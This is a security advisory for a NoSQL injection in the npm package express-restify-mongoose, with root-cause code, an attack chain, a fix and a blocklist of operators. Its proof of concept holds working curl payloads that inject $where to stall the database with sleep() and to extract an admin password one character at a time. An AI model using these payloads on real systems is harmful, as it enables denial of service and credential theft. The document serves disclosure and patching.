---
id: "ghsa-5r4m-2pw8-7gvw"
title: "GHSA-5r4m-2pw8-7gvw: express-restify-mongoose: NoSQL injection via unfiltered $where/$function/$accumulator in user-supplied query parameter"
aliases:
  - "GHSA-5r4m-2pw8-7gvw"
  - "CVE-2026-85281"
order: 79738792
ghsa:
  id: "GHSA-5r4m-2pw8-7gvw"
  severity: "HIGH"
  published: "2026-12-07T22:58:45Z"
  modified: "2026-12-07T22:58:46Z"
  ecosystems:
    - "npm"
  packages:
    - "express-restify-mongoose"
  cwes:
    - "CWE-943"
---

# GHSA-5r4m-2pw8-7gvw: express-restify-mongoose: NoSQL injection via unfiltered \$where/\$function/\$accumulator in user-supplied query parameter

| Field | Value |
| --- | --- |
| Advisory | GHSA-5r4m-2pw8-7gvw |
| Aliases | CVE-2026-85281 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N` |
| Weaknesses | [CWE-943](https://cwe.mitre.org/data/definitions/943.html) |
| Published | 2026-12-07T22:58:45Z |
| Modified | 2026-12-07T22:58:46Z |
| Reviewed by GitHub | 2026-12-07T22:58:45Z |
| Published by NVD | 2026-12-07T18:18:05Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | express-restify-mongoose | introduced 0, fixed 9.0.13 |  |

## Details

#### Summary

express-restify-mongoose accepts arbitrary MongoDB query operators from HTTP query parameters without sanitization. An unauthenticated remote attacker can inject `$where` (or `$function`/`$accumulator` in aggregate contexts) to execute server-side JavaScript on the MongoDB instance, enabling denial of service via `sleep()`, boolean-based data exfiltration of any field value, and authentication bypass.

#### Affected component / versions

- Package: `express-restify-mongoose` (npm)
- Affected versions: all versions through latest (tested against 8.x)
- Vulnerable files:
  - `src/getQuerySchema.ts` (accepts arbitrary query objects)
  - `src/buildQuery.ts` (passes query to Mongoose `.where()` without filtering)

#### Details

##### Root cause (CWE-943, CWE-94)

`src/getQuerySchema.ts` line ~79:
```typescript
const QuerySchema = z
  .preprocess((value) => {
    if (!allowRegex && `${value}`.toLowerCase().includes("$regex")) {
      throw new Error("regex_not_allowed");
    }
    if (typeof value !== "string") {
      return value;
    }
    return JSON.parse(value);
  }, z.record(z.unknown()))   // <-- accepts ANY key including $where/$function/$accumulator
```

`src/buildQuery.ts` line ~20:
```typescript
if (queryOptions.query) {
  query.where(queryOptions.query);  // <-- passes directly to Mongoose
}
```

The `$regex` operator is the ONLY operator checked. `$where`, `$function`, and `$accumulator` pass through unchecked. Mongoose's `sanitizeFilter` option (which blocks `$where`) is OFF by default and not enabled by express-restify-mongoose.

##### Reachability / trust boundary

The `query` parameter is parsed from the HTTP request's URL query string in `src/middleware/prepareQuery.ts`:
```typescript
req.erm.query = getQueryOptionsSchema({ allowRegex: options.allowRegex })
  .parse(req.query || {});
```

The REST endpoints (`GET /api/v1/<Model>`) are public by default -- express-restify-mongoose does not add authentication middleware. Any remote client can send a crafted `query` parameter. The library explicitly intends to expose MongoDB query capabilities via REST while providing safety through schema validation (evidenced by the `$regex` check and the `allowRegex` option). The omission of `$where`/`$function`/`$accumulator` from the blocklist is an oversight, not a design choice.

##### Attack chain

1. Attacker sends `GET /api/v1/User?query={"$where":"sleep(5000)"}` to a server using express-restify-mongoose.
2. `prepareQuery` middleware parses the query string via `getQueryOptionsSchema().parse()`.
3. The Zod schema `z.record(z.unknown())` accepts `{"$where":"sleep(5000)"}` without filtering.
4. `buildQuery()` calls `query.where({"$where":"sleep(5000)"})`.
5. Mongoose passes the query to MongoDB, which evaluates `sleep(5000)` as server-side JavaScript against every document in the collection.

#### Impact

- **Denial of Service**: `sleep(N)` blocks the MongoDB database thread for N milliseconds per document. A collection with 100,000 documents and `sleep(100)` blocks the thread for ~2.7 hours.
- **Data exfiltration**: Boolean-based extraction of any field value, including passwords, secrets, API keys. Example: `$where: "this.password[0] == 'a'"` returns documents only when the condition is true, allowing character-by-character extraction.
- **Authentication bypass**: `$where: "return true"` overrides any intended query conditions.

Default configuration. No authentication or special config required.

#### Proof of concept (deployed, both directions)

Environment: express-restify-mongoose 8.x, mongoose 8.x, MongoDB 6.0, Node.js v26.0.0.

##### POSITIVE (vulnerable): DoS via sleep

```
$ time curl -s 'http://localhost:3456/api/v1/User?query={"$where":"sleep(2000)"}'
[]
real    6.040s
```

6 seconds for 3 documents (3 x 2000ms = 6s). Confirms per-document JS execution.

##### POSITIVE (vulnerable): boolean-based password extraction

```
$ curl -s 'http://localhost:3456/api/v1/User?query={"$where":"this.role==%27admin%27 %26%26 this.password[0]==%27s%27"}'
[{"_id":"...","username":"admin","password":"supersecret123","role":"admin"}]
```

Confirms admin password starts with 's'. Repeat with index [1], [2], ... to extract full password.

##### NEGATIVE control (benign input):

```
$ curl -s 'http://localhost:3456/api/v1/User?query={"username":"admin"}'
[{"_id":"...","username":"admin","password":"supersecret123","email":"admin@test.com","role":"admin"}]
```

Normal field-value query works correctly.

#### Remediation / fix

Add a blocklist check for MongoDB server-side JavaScript operators in `getQuerySchema.ts`. The check should recursively inspect query object keys and reject any key matching `$where`, `$function`, `$accumulator`, `$expr`, or `$jsonSchema`:

```typescript
const BLOCKED_OPERATORS = new Set(['$where', '$function', '$accumulator', '$expr', '$jsonSchema']);

function containsBlockedOperator(obj: unknown): string | null {
  if (!obj || typeof obj !== 'object') return null;
  if (Array.isArray(obj)) {
    for (const item of obj) {
      const found = containsBlockedOperator(item);
      if (found) return found;
    }
    return null;
  }
  for (const key of Object.keys(obj)) {
    if (BLOCKED_OPERATORS.has(key)) return key;
    const found = containsBlockedOperator((obj as Record<string, unknown>)[key]);
    if (found) return found;
  }
  return null;
}
```

Apply in `QuerySchema`:
```typescript
const QuerySchema = z
  .preprocess((value) => {
    // ... existing $regex check ...
    const parsed = typeof value === "string" ? JSON.parse(value) : value;
    const blocked = containsBlockedOperator(parsed);
    if (blocked) {
      throw new Error(`operator_not_allowed: ${blocked}`);
    }
    return parsed;
  }, z.record(z.unknown()))
```

Alternatively, enable Mongoose's built-in `sanitizeFilter` on all queries built by the library.

#### Credit

Reported by tonghuaroot (tonghuaroot@gmail.com).

## References

- WEB: <https://github.com/florianholzapfel/express-restify-mongoose/security/advisories/GHSA-5r4m-2pw8-7gvw>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-85281>
- WEB: <https://github.com/florianholzapfel/express-restify-mongoose/commit/a76fa1134b102af8306ccada617f7678e65db6ba>
- WEB: <https://github.com/florianholzapfel/express-restify-mongoose/commit/db9b8dcc0539a8f4ec5149e93840b95d47dcfd83>
- PACKAGE: <https://github.com/florianholzapfel/express-restify-mongoose>
- WEB: <https://github.com/florianholzapfel/express-restify-mongoose/releases/tag/9.0.13>
